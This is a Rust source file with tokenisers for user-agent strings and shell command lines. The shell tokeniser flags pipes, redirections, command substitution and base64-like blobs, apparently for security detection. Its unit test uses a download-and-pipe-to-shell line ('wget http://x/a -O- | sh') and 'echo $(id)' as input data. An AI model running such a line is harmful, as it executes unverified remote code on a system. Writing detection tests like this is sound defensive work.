//! Tokenisers: user agents and command lines. Bounded in tokens and token length.

use crate::annotations::{CommandTokens, FieldRef, NormFlag, ProductToken, UserAgentTokens};

/// Longest token kept (longer ones are cut).
const MAX_TOKEN: usize = 512;

fn cut(s: &str) -> String {
    if s.len() <= MAX_TOKEN {
        return s.to_owned();
    }
    let mut end = MAX_TOKEN;
    while end > 0 && !s.is_char_boundary(end) {
        end -= 1;
    }
    s.get(..end).unwrap_or("").to_owned()
}

/// Splits a user agent into product tokens and comments.
pub fn user_agent(ua: &str, max_tokens: usize) -> UserAgentTokens {
    let mut out = UserAgentTokens::default();
    let mut chars = ua.char_indices().peekable();
    let mut word = String::new();
    let flush = |word: &mut String, out: &mut UserAgentTokens| {
        if word.is_empty() {
            return;
        }
        let (name, version) = match word.split_once('/') {
            Some((n, v)) => (n.to_owned(), Some(cut(v))),
            None => (word.clone(), None),
        };
        out.products.push(ProductToken {
            name: cut(&name),
            version,
        });
        word.clear();
    };
    while let Some((_, c)) = chars.next() {
        if out.products.len() + out.comments.len() >= max_tokens {
            out.truncated = true;
            break;
        }
        match c {
            '(' => {
                flush(&mut word, &mut out);
                let mut depth = 1usize;
                let mut comment = String::new();
                for (_, c) in chars.by_ref() {
                    match c {
                        '(' => {
                            depth += 1;
                            comment.push(c);
                        }
                        ')' => {
                            depth -= 1;
                            if depth == 0 {
                                break;
                            }
                            comment.push(c);
                        }
                        _ => comment.push(c),
                    }
                    if comment.len() > MAX_TOKEN * 4 {
                        out.truncated = true;
                        break;
                    }
                }
                for part in comment.split(';') {
                    let p = part.trim();
                    if !p.is_empty() && out.comments.len() < max_tokens {
                        out.comments.push(cut(p));
                    }
                }
            }
            c if c.is_whitespace() => flush(&mut word, &mut out),
            c => {
                if word.len() < MAX_TOKEN * 2 {
                    word.push(c);
                }
            }
        }
    }
    flush(&mut word, &mut out);
    out
}

/// Splits a shell command line into words and operators, POSIX-like: single quotes, double
/// quotes with backslash escapes, backslash escapes outside quotes; operators `;` `|` `||`
/// `&&` `&` `>` `>>` `<` `<<`; command substitution (`$(…)`, backticks) and long base64-like
/// words are flagged.
pub fn command_line(source: FieldRef, line: &str, max_tokens: usize) -> CommandTokens {
    let mut argv: Vec<String> = Vec::new();
    let mut operators: Vec<String> = Vec::new();
    let mut flags: Vec<NormFlag> = Vec::new();
    let mut truncated = false;
    let mut word = String::new();
    let mut in_word = false;
    let mut chars = line.chars().peekable();

    let push_word = |word: &mut String, in_word: &mut bool, argv: &mut Vec<String>| {
        if *in_word {
            argv.push(cut(word));
            word.clear();
            *in_word = false;
        }
    };

    while let Some(c) = chars.next() {
        if argv.len() + operators.len() >= max_tokens {
            truncated = true;
            break;
        }
        match c {
            '\'' => {
                in_word = true;
                let mut closed = false;
                for c in chars.by_ref() {
                    if c == '\'' {
                        closed = true;
                        break;
                    }
                    word.push(c);
                }
                if !closed {
                    flags.push(NormFlag::UnbalancedQuote);
                }
            }
            '"' => {
                in_word = true;
                let mut closed = false;
                while let Some(c) = chars.next() {
                    match c {
                        '"' => {
                            closed = true;
                            break;
                        }
                        '\\' => {
                            if let Some(n) = chars.next() {
                                word.push(n);
                            }
                        }
                        '`' => {
                            flags.push(NormFlag::CommandSubstitution);
                            word.push(c);
                        }
                        '$' if chars.peek() == Some(&'(') => {
                            flags.push(NormFlag::CommandSubstitution);
                            word.push(c);
                        }
                        _ => word.push(c),
                    }
                }
                if !closed {
                    flags.push(NormFlag::UnbalancedQuote);
                }
            }
            '\\' => {
                in_word = true;
                if let Some(n) = chars.next() {
                    word.push(n);
                }
            }
            '`' => {
                flags.push(NormFlag::CommandSubstitution);
                in_word = true;
                word.push(c);
            }
            '$' if chars.peek() == Some(&'(') => {
                flags.push(NormFlag::CommandSubstitution);
                in_word = true;
                word.push(c);
            }
            ';' | '|' | '&' | '>' | '<' => {
                push_word(&mut word, &mut in_word, &mut argv);
                let mut op = String::from(c);
                if let Some(&n) = chars.peek() {
                    let pair = matches!((c, n), ('|', '|') | ('&', '&') | ('>', '>') | ('<', '<'));
                    if pair {
                        op.push(n);
                        chars.next();
                    }
                }
                match op.as_str() {
                    "|" => flags.push(NormFlag::Pipe),
                    ">" | ">>" | "<" | "<<" => flags.push(NormFlag::Redirection),
                    _ => {}
                }
                flags.push(NormFlag::ShellMetachar);
                operators.push(op);
            }
            c if c.is_whitespace() => push_word(&mut word, &mut in_word, &mut argv),
            c => {
                in_word = true;
                if word.len() < MAX_TOKEN * 8 {
                    word.push(c);
                }
            }
        }
    }
    push_word(&mut word, &mut in_word, &mut argv);
    if argv.iter().any(|w| looks_base64(w)) {
        flags.push(NormFlag::Base64Blob);
    }
    flags.sort();
    flags.dedup();
    CommandTokens {
        source,
        argv,
        operators,
        flags,
        truncated,
    }
}

fn looks_base64(w: &str) -> bool {
    w.len() >= 40
        && w.bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=' | b'-' | b'_'))
        && w.bytes().any(|b| b.is_ascii_digit())
        && w.bytes().any(|b| b.is_ascii_uppercase())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn r() -> FieldRef {
        FieldRef {
            path: "process.command_line".into(),
            index: None,
        }
    }

    #[test]
    fn ua() {
        let t = user_agent("Mozilla/5.0 (Windows NT 10.0; Win64; x64) curl/8.1", 32);
        assert_eq!(t.products.len(), 2);
        assert_eq!(t.products[1].name, "curl");
        assert_eq!(t.comments, vec!["Windows NT 10.0", "Win64", "x64"]);
    }

    #[test]
    fn shell() {
        let t = command_line(
            r(),
            "cd /tmp; wget http://x/a -O- | sh 'a b' \"c\\\"d\" >/dev/null",
            64,
        );
        assert_eq!(
            t.argv,
            vec![
                "cd",
                "/tmp",
                "wget",
                "http://x/a",
                "-O-",
                "sh",
                "a b",
                "c\"d",
                "/dev/null"
            ]
        );
        assert_eq!(t.operators, vec![";", "|", ">"]);
        assert!(t.flags.contains(&NormFlag::Pipe));
        assert!(t.flags.contains(&NormFlag::Redirection));
        let t = command_line(r(), "echo $(id) 'open", 64);
        assert!(t.flags.contains(&NormFlag::CommandSubstitution));
        assert!(t.flags.contains(&NormFlag::UnbalancedQuote));
        let t = command_line(r(), "a b c d e f", 3);
        assert!(t.truncated);
    }
}
